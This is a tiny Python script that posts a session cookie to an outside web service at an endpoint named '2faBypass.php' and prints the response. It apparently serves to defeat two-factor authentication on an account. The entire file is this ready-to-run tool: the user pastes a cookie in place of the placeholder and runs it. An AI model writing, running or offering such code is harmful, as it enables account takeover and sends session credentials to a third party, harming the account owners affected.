import requests

json = {
    'Cookie': 'EnterCookieHere',
    'Type': 'AllBypass',
}

response = requests.post(
    'https://immortal.rs/api/misc/2faBypass.php',
    json=json,
)


print(response.text)